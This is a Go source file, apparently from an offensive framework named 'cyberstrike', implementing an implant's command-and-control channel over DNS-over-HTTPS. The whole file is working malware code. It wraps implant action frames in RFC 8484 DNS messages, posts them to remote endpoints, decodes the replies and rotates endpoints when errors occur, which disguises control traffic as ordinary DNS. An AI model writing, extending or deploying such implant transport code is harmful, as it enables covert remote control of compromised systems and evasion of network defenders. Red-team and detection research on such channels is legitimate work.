package main

import (
	"context"
	"fmt"
	"net/http"
	"net/url"
	"strings"

	"github.com/cyberstrike/cyberstrike/internal/dohwire"
)

// dohCarrierURL resolves an RFC 8484 POST endpoint from a doh://, dohs:// or
// http(s) endpoint URL. Plain doh:// maps to https (outer TLS certificate is
// not pinned; Noise_IK inside remains the authentication boundary).
func dohCarrierURL(raw string) (string, error) {
	u, err := url.Parse(strings.TrimSpace(raw))
	if err != nil {
		return "", fmt.Errorf("implant: doh endpoint parse: %w", err)
	}
	if u.Host == "" {
		return "", fmt.Errorf("implant: doh endpoint missing host %q", raw)
	}
	switch strings.ToLower(u.Scheme) {
	case "doh":
		u.Scheme = "https"
	case "doh+http":
		// Lab/plain-HTTP DoH carrier (e.g. behind a TLS-terminating proxy).
		u.Scheme = "http"
	case "dohs", "http", "https":
	default:
		return "", fmt.Errorf("implant: unsupported doh scheme %q", u.Scheme)
	}
	if u.Path == "" || u.Path == "/" {
		u.Path = "/dns-query"
	}
	return u.String(), nil
}

// postDoH carries one action frame as an RFC 8484 application/dns-message
// request/response body.
func (c *implantClient) postDoH(ctx context.Context, ep endpointState, body []byte, transportID string) ([]byte, int, error) {
	target, err := dohCarrierURL(ep.URL)
	if err != nil {
		c.rotateEndpoint()
		return nil, 0, err
	}
	frame := buildCarrierActionFrame(body, transportID)
	query, err := dohwire.EncodeQuery(frame)
	if err != nil {
		return nil, 0, fmt.Errorf("implant: doh encode: %w", err)
	}
	headers := map[string]string{
		"Content-Type": "application/dns-message",
		"Accept":       "application/dns-message",
	}
	data, status, err := c.postRaw(ctx, http.MethodPost, target, "", headers, query)
	if err != nil {
		c.rotateEndpoint()
		return nil, 0, fmt.Errorf("implant: doh post: %w", err)
	}
	if status != http.StatusOK {
		c.rotateEndpoint()
		return data, status, fmt.Errorf("implant: doh response status %d", status)
	}
	reply, err := dohwire.DecodeResponse(data)
	if err != nil {
		c.rotateEndpoint()
		return nil, status, fmt.Errorf("implant: doh decode: %w", err)
	}
	out, st, errMsg, derr := decodeWSGatewayReply(reply)
	if derr != nil {
		c.rotateEndpoint()
		return nil, 0, fmt.Errorf("implant: doh reply: %w", derr)
	}
	if st != http.StatusOK {
		return []byte(errMsg), st, nil
	}
	return out, http.StatusOK, nil
}
